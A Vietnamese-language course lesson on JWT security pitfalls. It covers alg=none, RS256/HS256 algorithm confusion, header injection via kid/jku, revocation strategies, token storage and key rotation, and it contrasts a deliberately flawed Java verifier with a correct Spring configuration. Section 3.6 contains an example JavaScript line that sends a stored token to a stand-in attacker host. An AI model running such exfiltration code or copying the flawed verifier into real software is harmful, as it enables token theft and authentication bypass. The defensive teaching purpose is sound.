---
id: SEC-03
title: "JWT pitfalls"
domain: 01-software-engineering/security
phase: Y1Q4
kind: lesson
status: draft
prerequisites: [SEC-02]
related_lessons: []
related_existing: []
last_updated: 2026-12-25
---

# SEC-03 · JWT pitfalls

> **TL;DR** — JWT là một tờ giấy *có chữ ký*, không phải phong bì *niêm kín*: ai cầm cũng đọc được nội dung.
> - Kiểm tra **bằng thuật toán do server ấn định**, không theo `alg` trong token. Đó là gốc của `alg=none` và nhầm RS256/HS256.
> - Stateless nghĩa là **không thu hồi được**: chữa bằng hạn ngắn + refresh token thu hồi được, hoặc danh sách chặn theo `jti`.
> - Trong trình duyệt: cookie `HttpOnly` an toàn hơn `localStorage`, vì một XSS là đọc hết `localStorage`.
> - Một web app một backend: session cookie thường tốt hơn JWT.

## 🧭 Brief

| | |
| :--- | :--- |
| **Loại** | Bài học |
| **Giai đoạn** | Năm 1 · Q4 |
| **Chủ đề** | Application Security |
| **Tiên quyết** | [SEC-02](../02-authn-authz-oauth2-oidc/README.md) |

**Phạm vi bắt buộc**
- cấu trúc JWT
- alg=none
- HS vs RS
- thu hồi token
- lưu token ở đâu
- thời hạn token

**Câu hỏi sâu — nội dung phải giúp trả lời được**
- Làm sao logout khi dùng JWT stateless? → §3.5
- Lưu JWT trong localStorage nguy hiểm ra sao? → §3.6

**Ý tưởng lab / demo**
- Tấn công thử alg confusion trên verifier viết sai, sửa đúng

**Tài liệu gốc gợi ý**
- OWASP Top 10
- OWASP Cheat Sheet Series
- RFC 6749, OIDC Core
- Threat Modeling (Shostack)

**Gói đầu ra**
- [x] `README.md` — lý thuyết theo [lesson-template](../../../docs/templates/lesson-template.md)
- [x] `exercises.md` — bài tập L1/L2/L3 theo [exercises-template](../../../docs/templates/exercises-template.md)
- [x] `solutions.md` — đáp án theo [solutions-template](../../../docs/templates/solutions-template.md)
- [x] `lab/` — code demo chạy được + `lab/README.md` theo [lab-template](../../../docs/templates/lab-template.md)
- [ ] _(người học)_ `my-notes.md` — **agent không tạo**

---

<!-- Nội dung bắt đầu từ đây -->

## 🗓️ Lộ trình học bài này (2 buổi + lab)

| Buổi | Đọc | Làm | Biết mình đã xong khi |
| :---: | :--- | :--- | :--- |
| 1 (60') | §1–§3.4 | E1, E2, [lab/](./lab/README.md) phần tấn công | tự giả mạo được token trên verifier viết sai |
| 2 (75') | §3.5–§4 | E3, E4 | so được bốn cách thu hồi và chọn được một |
| 3 | §5–§8 | E5–E8 | viết được checklist kiểm tra JWT cho code review |

**Hướng tiếp cận:** đóng vai kẻ tấn công ở phần đầu. Khi đã tự tay giả mạo được token admin, bạn sẽ không bao giờ quên ấn định thuật toán.

## 1. Vấn đề: tại sao phải biết cái này?

"Dùng JWT cho hiện đại, khỏi cần session." Ba tháng sau: nhân viên bị sa thải lúc 9 giờ vẫn truy cập tới 9 giờ hôm sau vì token hạn 24 giờ. Kiểm toán hỏi "cách thu hồi quyền ngay lập tức?". Câu trả lời duy nhất đội có: đổi khóa ký, tức *đăng xuất 200.000 người*.

## 2. Mô hình tư duy (mental model)

**Ẩn dụ:** séc ngân hàng đã ký. Ai cũng đọc được số tiền. Chữ ký chống *sửa*, không chống *đọc*, và tờ séc đã đưa ra thì không tự biến mất khi bạn đổi ý.

```mermaid
flowchart LR
    subgraph T["JWT = 3 phần Base64URL"]
      H["header<br/>{alg, kid}"] --- P["payload<br/>{sub, exp, aud…}"] --- S["chữ ký<br/>của header.payload"]
    end
    T --> V{"Server kiểm tra"}
    V --> A["thuật toán ĐÃ ẤN ĐỊNH"] --> B["chữ ký"] --> C["iss, aud, exp, nbf"] --> D[tin payload]
```
**Chỗ ẩn dụ không còn đúng:** ngân hàng tự biết chữ ký trông thế nào. Một verifier viết ẩu lại *hỏi tờ séc* xem nên kiểm tra bằng cách nào.

## 3. Cơ chế bên trong

### 3.1 Cấu trúc
`base64url(header) . base64url(payload) . base64url(signature)`. Base64 là *mã hóa ký tự*, không phải mã hóa bảo mật. Không đặt số CMND, lương, quyền nội bộ nhạy cảm vào payload. Cần kín thì dùng JWE, hoặc tốt hơn: đừng đưa vào.

Claim chuẩn: `iss` ai cấp, `sub` ai, `aud` cho ai, `exp` hết hạn, `nbf` chưa dùng trước, `iat` cấp lúc, `jti` mã duy nhất.

### 3.2 Tấn công `alg=none`
Chuẩn cho phép token không ký. Thư viện cũ đọc `alg` từ header rồi làm theo. Kẻ tấn công sửa payload thành `"role":"ADMIN"`, đặt `alg` = `none`, để trống chữ ký. Verifier thấy "không cần kiểm tra" và cho qua.

### 3.3 HS256, RS256 và algorithm confusion
| | HS256 | RS256 / ES256 / EdDSA |
| :--- | :--- | :--- |
| Khóa | **một** khóa bí mật chung | riêng để ký, công khai để kiểm |
| Ai kiểm được thì | cũng **ký** được | chỉ kiểm được |
| Hợp với | một service tự ký tự kiểm | nhiều service, IdP |

**Confusion:** server dùng RS256, khóa công khai ai cũng biết. Kẻ tấn công ký token bằng **HS256, lấy chính khóa công khai làm bí mật**. Verifier viết kiểu `verify(token, key)` đọc `alg=HS256` và dùng `key` (khóa công khai) làm khóa HMAC → khớp.

HS256 với bí mật yếu (`secret123`): dò offline bằng hashcat từ *một* token bất kỳ. Khóa phải ≥ 256 bit ngẫu nhiên.

### 3.4 Các bẫy ở header
- `kid`: dùng để *tra* khóa. Nối thẳng vào SQL hay đường dẫn file là injection.
- `jku`, `x5u`, `jwk`: token tự chỉ nơi lấy khóa. Bỏ qua hoàn toàn, chỉ dùng JWKS đã cấu hình.

### 3.5 Làm sao logout khi dùng JWT stateless?
Đăng xuất ở client chỉ là quên token; bản sao vẫn dùng được. Các cách:

| Cách | Hiệu lực sau | Giá |
| :--- | :--- | :--- |
| **Hạn ngắn (5–15') + refresh token thu hồi được** | tới khi access token hết hạn | mỗi 10 phút một lần xin lại |
| Danh sách chặn theo `jti` trong Redis, TTL = hạn còn lại | ngay | tra Redis mỗi request |
| `token_version` theo người dùng: tăng khi đăng xuất/đổi mật khẩu | ngay (tùy cache) | tra theo người dùng, đăng xuất mọi thiết bị |
| Đổi khóa ký | ngay | đăng xuất *tất cả mọi người* |

Hai cách giữa phá tính stateless. Nếu mỗi request đều phải tra kho, hãy hỏi thẳng: *sao không dùng session?*

**Khuyên dùng:** cách một làm nền, cộng cách hai chỉ cho endpoint nhạy cảm (chuyển tiền, quản trị).

### 3.6 Lưu JWT trong localStorage nguy hiểm ra sao?
`localStorage` đọc được bởi *mọi* JavaScript trên trang. Một XSS, hoặc một thư viện npm bị cài mã độc:
```js
fetch('https://evil.example/?t=' + localStorage.getItem('token'))
```
Kẻ tấn công mang token *đi nơi khác*, dùng tới khi hết hạn, kể cả khi nạn nhân đã đóng máy.

Cookie `HttpOnly; Secure; SameSite=Lax`: script không đọc được. XSS vẫn gửi được request *từ trình duyệt nạn nhân*, nên không phải miễn nhiễm, nhưng không mang token đi được và dừng khi tab đóng. Đổi lại phải lo CSRF ([SEC-04](../04-injection-xss-csrf/README.md)).

Thứ tự ưu tiên: BFF + cookie session > cookie `HttpOnly` chứa token > token trong bộ nhớ JS (mất khi tải lại) > `localStorage`.

### 3.7 Hạn bao lâu?
`exp` = khoảng thời gian bạn chấp nhận kẻ trộm dùng token. Access 5–15 phút. Refresh: xoay vòng, có hạn tuyệt đối. Cho lệch đồng hồ ≤ 60 giây.

## 4. Code minh họa

### 4.1 Sai
```java
String alg = header.get("alg");                       // ❌ hỏi token xem kiểm tra kiểu gì
if (alg.equals("none")) return payload;
if (alg.equals("HS256")) return hmacValid(token, keyBytes) ? payload : reject();
if (alg.equals("RS256")) return rsaValid(token, publicKey) ? payload : reject();
```
Lỗi thường gặp hơn: `JWT.decode(token)` / `parseClaimsJwt` (không kiểm tra) thay vì `verify`.

### 4.2 Đúng
```java
@Bean
JwtDecoder jwtDecoder() {
    NimbusJwtDecoder decoder = NimbusJwtDecoder.withJwkSetUri(jwksUri)
            .jwsAlgorithm(SignatureAlgorithm.RS256)                 // chỉ chấp nhận đúng một loại
            .build();
    OAuth2TokenValidator<Jwt> audience = new JwtClaimValidator<List<String>>("aud",
            aud -> aud != null && aud.contains("shop-api"));
    decoder.setJwtValidator(new DelegatingOAuth2TokenValidator<>(
            JwtValidators.createDefaultWithIssuer(issuer), audience));   // iss, exp, nbf + aud
    return decoder;
}
```

### 4.3 Xoay khóa
JWKS chứa nhiều khóa, mỗi khóa một `kid`: (1) thêm khóa mới vào JWKS, chờ cache hết hạn; (2) ký bằng khóa mới; (3) chờ quá hạn token dài nhất rồi gỡ khóa cũ. Bỏ bước 1 → 401 hàng loạt.

| Quyết định | Lý do nghiệp vụ | Lý do kỹ thuật |
| :--- | :--- | :--- |
| RS256/ES256 qua nhiều service | một service bị chiếm không giả mạo được người dùng | chỉ IdP giữ khóa riêng |
| Hạn 10 phút | nghỉ việc mất quyền trong 10 phút | giới hạn thiệt hại khi lộ |
| Kiểm tra `jti` cho chuyển tiền | thu hồi tức thì ở nơi đáng | chỉ tốn Redis cho ít request |

### 4.4 Legacy corner
Java 7: jjwt đời cũ và nimbus cũ có lỗ hổng đã công bố; kiểm tra phiên bản. JBoss: `JSESSIONID` + session replication đã giải bài toán đăng nhập từ lâu; "nâng cấp lên JWT" cho một ứng dụng WAR là bước lùi về khả năng thu hồi.

## 5. Quan sát & đo đạc
- Đếm lý do từ chối: chữ ký sai, `alg` lạ, sai `aud`, hết hạn. `alg` lạ > 0 = có người đang thử.
- Kích thước token; > 4 KB thì cookie không chứa được, > 8 KB thì proxy từ chối.
- **Không log token.** Log `jti` hoặc 8 ký tự băm.

## 6. Trade-offs & khi nào KHÔNG dùng
| | Session server | JWT |
| :--- | :--- | :--- |
| Thu hồi | ngay | khó |
| Tra kho mỗi request | có (Redis ~1 ms) | không |
| Nhiều service, nhiều miền | khó | dễ |
| Kích thước | 32 byte | 1–2 KB |

Dùng JWT cho: service với service, kết quả của IdP, link một lần có hạn ngắn. Không dùng làm "session cho web app".

## 7. Cạm bẫy production
1. **`decode` thay vì `verify`.**
2. **Dùng chung bí mật HS256 giữa môi trường** — token dev vào được production.
3. **Token trong URL** — vào log proxy, header `Referer`.
4. **Tin `role` trong token 24 giờ** — hạ quyền không có hiệu lực.
5. **Một khóa ký nhiều loại token** (đăng nhập, đặt lại mật khẩu) không có claim phân loại — dùng lẫn cho nhau.

## 8. Liên hệ thực tế công việc
- Tìm trong code chỗ kiểm tra JWT. Trả lời: thuật toán ấn định ở đâu? `aud`, `iss` có kiểm tra không? Khóa nằm ở đâu, xoay lần cuối bao giờ?

## 9. Self-check — Explain-back
1. Giải thích algorithm confusion từng bước.
2. Vì sao payload JWT không được chứa bí mật?
3. Bốn cách thu hồi, giá của mỗi cách.
4. localStorage và cookie `HttpOnly` khi có XSS: khác nhau gì?
5. Xoay khóa không gây 401 thế nào?

## 10. Cheatsheet 1 trang
- Ấn định `alg`; kiểm tra chữ ký → `iss` → `aud` → `exp`.
- Nhiều service → khóa bất đối xứng. HS256 → ≥ 256 bit ngẫu nhiên.
- Access ngắn + refresh xoay vòng. Nhạy cảm → tra `jti`.
- Không localStorage, không URL, không log.

## 11. Tài liệu tham khảo
- [RFC 7519](https://www.rfc-editor.org/rfc/rfc7519) (JWT), [RFC 8725](https://www.rfc-editor.org/rfc/rfc8725) (JWT Best Current Practices).
- Tim McLean — [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/).
- [OWASP — JWT for Java Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html).
- [PortSwigger — JWT attacks](https://portswigger.net/web-security/jwt).

---
➡️ Tiếp theo: [exercises.md](./exercises.md) · [lab/](./lab/README.md)
